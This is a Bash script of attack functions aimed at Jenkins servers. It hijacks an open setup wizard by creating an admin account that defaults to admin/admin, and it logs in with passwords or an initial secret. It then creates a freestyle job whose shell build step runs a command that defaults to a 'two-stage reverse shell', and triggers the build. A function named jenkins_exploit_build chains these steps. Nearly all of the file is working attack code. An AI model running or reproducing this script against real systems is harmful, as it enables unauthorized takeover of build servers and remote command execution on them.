#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

jenkins_setup_general() {
    if [[ -z $target_url ]]; then
        echo "target_url is not set"
        return 1
    fi
    response=$(curl -s -b $cookie_jar -c $cookie_jar "$target_url" $proxy_option)
    if [[ $response == *"Setup Wizard"* ]]; then
        echo "Setup Wizard is active"
    else
        echo "Setup Wizard is not active"
        return 1
    fi
    crumb=$(echo "$response" | grep -oP 'data-crumb-value="\K[^"]+')
    echo "Crumb: $crumb"
}

jenkins_setup_plugin() {
    if ! jenkins_setup_general; then
        return 1
    fi
    local json_data="{
    \"dynamicLoad\":true,
    \"plugins\": [
    ],
    \"Jenkins-Crumb\": \"$crumb\"
}"
    response=$(curl -s -b $cookie_jar -c $cookie_jar "$target_url/pluginManager/installPlugins" $proxy_option \
         -H "Jenkins-Crumb: $crumb" \
         -d "$json_data")

}

jenkins_setup_firstuser() {
    if ! jenkins_setup_general; then
        return 1
    fi
    if [[ -z $target_username ]]; then
        target_username="admin"
        echo "target_username is not set, defaulting to admin"
    fi
    if [[ -z $target_password ]]; then
        target_password="admin"
        echo "target_password is not set, defaulting to admin"
    fi
    local json_data="{
    \"username\": \"$target_username\",
    \"password1\": \"$target_password\",
    \"password2\": \"$target_password\",
    \"fullname\": \"$target_username\",
    \"Jenkins-Crumb\": \"$crumb\",
    \"\$redact\": [\"password1\", \"password2\"]
    }"
    json_data=$(urlencode "$json_data")
    response=$(curl -s -b $cookie_jar -c $cookie_jar "$target_url/setupWizard/createAdminUser" $proxy_option \
         -H "Jenkins-Crumb: $crumb" \
         -d "username=$target_username" \
         -d "password1=$target_password" \
         -d "password2=$target_password" \
         -d "fullname=$target_username" \
         -d "json=$json_data")
}

jenkins_configure_instance() {
    if ! jenkins_setup_general; then
        return 1
    fi
    local rootUrl="${target_url%/}/"
    json_data="{
    \"rootUrl\": \"$rootUrl\",
    \"Jenkins-Crumb\": \"$crumb\"
}"
    json_data=$(urlencode "$json_data")
    response=$(curl -s -b $cookie_jar -c $cookie_jar "$target_url/setupWizard/configureInstance" $proxy_option \
         -H "Jenkins-Crumb: $crumb" \
         -d "rootUrl=$(urlencode "$rootUrl")" \
         -d "Jenkins-Crumb=$(urlencode "$crumb")" \
         -d "json=$json_data" \
         -d "submit=Save")

}

jenkins_run_setup_wizard() {
    if ! jenkins_setup_general; then
        return 1
    fi
    jenkins_setup_plugin
    jenkins_setup_firstuser
    jenkins_configure_instance

}

jenkins_wait_for_update() {
    if [[ -z $target_url ]]; then
        echo "target_url is not set"
        return 1
    fi
    response=$(curl -s -b $cookie_jar -c $cookie_jar "$target_url" $proxy_option)    
    counter=0
    while true; do
        response=$(curl -s -b $cookie_jar -c $cookie_jar "$target_url/updateCenter/connectionStatus?siteId=default&_=1796204364188" $proxy_option)
        update_status=$(echo "$response" | jq .data.updatesite)
        echo "$update_status"
        if [[ $update_status == *"FAILED"* ]]; then
            echo "Update failed"
            return 1
        elif [[ $update_status == *"SUCCESS"* ]]; then
            echo "Update successful"
            return 0
        elif [[ $update_status == *"CHECKING"* ]]; then
            echo "Update checking"
            # Do not return, continue checking
        fi
        sleep 1
        ((counter++))
        if [[ $counter -ge 60 ]]; then
            echo "Update timed out"
            return 1
        fi
    done

}

jenkins_login_username() {
    if [[ -z $target_url ]]; then
        echo "target_url is not set"
        return 1
    fi
    if [[ -z $username ]]; then
        echo "username is not set"
        return 1
    fi
    if [[ -z $password ]]; then
        echo "password is not set"
        return 1
    fi
    if [[ -z $cookie_jar ]]; then
        cookie_jar=jenkins_cookie.txt
    fi
    response=$(curl -s -L -b $cookie_jar -c $cookie_jar "$target_url/j_spring_security_check" $proxy_option \
         -d "j_username=$username" \
         -d "j_password=$password" \
         -d "from=$(urlencode "$target_url")" \
         -d "submit=" )
    
    
}

jenkins_create_job() {
    if [[ -z $target_url ]]; then
        echo "target_url is not set"
        return 1
    fi
    if [[ -z $cookie_jar ]]; then
        echo "cookie_jar is not set"
        return 1
    fi
    if [[ -z $job_name ]]; then
        job_name="default_job_$(get_random)"
    fi
    response=$(curl -s -b $cookie_jar -c $cookie_jar "$target_url/newJob" $proxy_option)
    if [[ $response != *"New Item"* ]]; then
        echo "Failed to create new job, $response"
        return 1
    fi
    crumb=$(echo "$response" | grep -oP 'data-crumb-value="\K[^"]+')
    if [[ -z $crumb ]]; then
        echo "Failed to get crumb, $response"
        return 1
    fi
    echo "Crumb obtained: $crumb"
    json_data="{
        \"name\": \"$job_name\",
        \"mode\": \"hudson.model.FreeStyleProject\",
        \"Jenkins-Crumb\": \"$crumb\" \
    }"
    json_data=$(urlencode "$json_data")
    response=$(curl -s -b $cookie_jar -c $cookie_jar "$target_url/createItem" $proxy_option \
        -d "name=$job_name" \
        -d "mode=hudson.model.FreeStyleProject" \
        -d "Jenkins-Crumb=$crumb" \
        -d "json=$json_data")    

    if [[ $response == *"A job already exists with the name"* ]]; then
        echo "Job already exists, assume that is your intention"
    elif [[ $response == *"Error"* ]]; then
        echo "Job creation failed: $response"
        return 1
    fi
}

jenkins_configure_job() {
    if [[ -z $target_url ]]; then
        echo "target_url is not set"
        return 1
    fi
    if [[ -z $cookie_jar ]]; then
        echo "cookie_jar is not set"
        return 1
    fi
    if [[ -z $job_name ]]; then
        echo "job_name is not set"
        return 1
    fi
    response=$(curl -s -b $cookie_jar -c $cookie_jar "$target_url/job/$job_name/configure" $proxy_option)
    if [[ $response != *"Config [Jenkins]"* ]]; then
        echo "Failed to get job configuration page, $response"
        return 1
    fi
    crumb=$(echo "$response" | grep -oP 'data-crumb-value="\K[^"]+')
    if [[ -z $crumb ]]; then
        echo "Failed to get crumb, $response"
        return 1
    fi
    echo "Crumb obtained: $crumb"
    echo "$response" | grep -oP '<input[^>]*type="text"[^>]*name="([^"]*)"[^>]*>'
    current_input=$(get_post_current_input_from_response "$response")
    echo "Current input obtained: $current_input"
    local urlencode_name="true"
    hidden_inputs=$(get_post_hidden_input_from_response "$response" 2)
    if [[ -z $hidden_inputs ]]; then
        echo "Failed to get hidden inputs from response"
        echo "$response" > failed_response.html
        return 1
    fi
    if [[ -z $cmd ]]; then
        cmd=$(get_twostage_reverse_shell)
    fi
    echo "Hidden inputs obtained: $hidden_inputs"
    local json_data="{
\"enable\" :  true,
\"description\" : \"\",
\"properties\": {
    \"stapler-class-bag\": \"true\", 
    \"jenkins-model-BuildDiscarderProperty\": {
        \"specified\": false, 
        \"\": \"0\", 
        \"strategy\": {
            \"daysToKeepStr\": \"\", 
            \"numToKeepStr\": \"\", 
            \"artifactDaysToKeepStr\": \"\", 
            \"artifactNumToKeepStr\": \"\", 
            \"stapler-class\": \"hudson.tasks.LogRotator\", 
            \"\$class\": \"hudson.tasks.LogRotator\"}
        }, 
        \"hudson-model-ParametersDefinitionProperty\": { 
            \"specified\": false
        }
     }, 
    \"concurrentBuild\": false, 
    \"hasCustomQuietPeriod\": false, 
    \"quiet_period\": \"5\", 
    \"hasCustomScmCheckoutRetryCount\": false, 
    \"scmCheckoutRetryCount\": \"0\", 
    \"blockBuildWhenUpstreamBuilding\": false, 
    \"blockBuildWhenDownstreamBuilding\": false, 
    \"hasCustomWorkspace\": false, 
    \"customWorkspace\": \"\", 
    \"displayNameOrNull\": \"\", 
    \"scm\": {
        \"value\": \"0\", 
        \"stapler-class\": \"hudson.scm.NullSCM\", 
        \"\$class\": \"hudson.scm.NullSCM\"
    }, 
    \"builder\": {
        \"stapler-class\": \"hudson.tasks.Shell\", 
        \"\$class\": \"hudson.tasks.Shell\", 
        \"command\": \"$cmd\", 
        \"\": \"\", 
        \"unstableReturn\": \"\"
    }, 
    \"Submit\": \"\", 
    \"core:apply\": \"\", 
    \"Jenkins-Crumb\": \"$crumb\"
}"
    json_data=$(urlencode "$json_data")
    response=$(curl -s -b $cookie_jar -c $cookie_jar "$target_url/job/$job_name/configSubmit" $proxy_option \
        -d "stapler-class=hudson.tasks.Shell" \
        -d "%25cclass=hudson.tasks.Shell" \
        -d "command=$(urlencode "$cmd")" \
        -d "Jenkins-Crumb=$crumb" \
        -d "json=$json_data")
    
}

jenkins_build_job() {
    if [[ -z $job_name ]]; then
        echo "Job name is required"
        return 1
    fi
    response=$(curl -s -b $cookie_jar -c $cookie_jar "$target_url/job/$job_name/" $proxy_option)
    if [[ $response != *"$job_name [Jenkins]"* ]]; then
        echo "Job $job_name does not exist"
        return 1
    fi
    crumb=$(echo "$response" | grep -oP 'data-crumb-value="\K[^"]+')
    if [[ -z $crumb ]]; then
        echo "Failed to get crumb, $response"
        return 1
    fi
    response=$(curl -i -s -X POST -b $cookie_jar -c $cookie_jar "$target_url/job/$job_name/build?delay=0sec" $proxy_option \
        -H "Jenkins-Crumb: $crumb")
    if [[ $response != *"queue/item"* ]]; then
        echo "Build was not successful"
        return 1
    fi
}

jenkins_exploit_build() {
    if jenkins_create_job; then
        if jenkins_configure_job; then
            if jenkins_build_job; then
                echo "Job built successfully"
            else
                echo "Failed to build job"
            fi
        else
            echo "Failed to configure job"
        fi
    else
        echo "Failed to create job"
    fi
}

jenkins_login_secret() {
    if [[ ! -z "$1" ]]; then
        target_url="$1"
    fi
    if [[ -z $target_url ]]; then
        echo "target_url is not set"
        return 1
    fi
    if [[ -z $cookie_jar ]]; then
        cookie_jar="jenkins_cookie.txt"
        echo "cookie_jar is not set, using default $cookie_jar"
    fi    
    local hidden_inputs=$(get_post_hidden_inputs "$target_url/login?from=%2F" )
    if [[ -z $hidden_inputs ]]; then
        echo "Failed to get hidden inputs"
        return 1
    fi
    echo "Hidden inputs: $hidden_inputs"
    local local_json_data="{"
    hidden_inputs_split=$(echo "$hidden_inputs" | tr '&' '\n')
    for hidden_input in $hidden_inputs_split; do
        key=$(echo "$hidden_input" | cut -d '=' -f 1)
        value=$(echo "$hidden_input" | cut -d '=' -f 2)
        local_json_data+="\"$key\":\"$value\","
    done
    local_json_data+="\"j_password\":\"$secret\""
    local_json_data+="\"\$redact\":\"j_password\""
    local_json_data+="}"
    echo "Local JSON data: $local_json_data"
    local_json_data=$(urlencode "$local_json_data")
    response=$(curl -L -s -b $cookie_jar -c $cookie_jar "$target_url/j_spring_security_check" $proxy_option \
            -d "$hidden_inputs" \
            -d "j_password=$secret" \
            -d "json=$local_json_data")

}
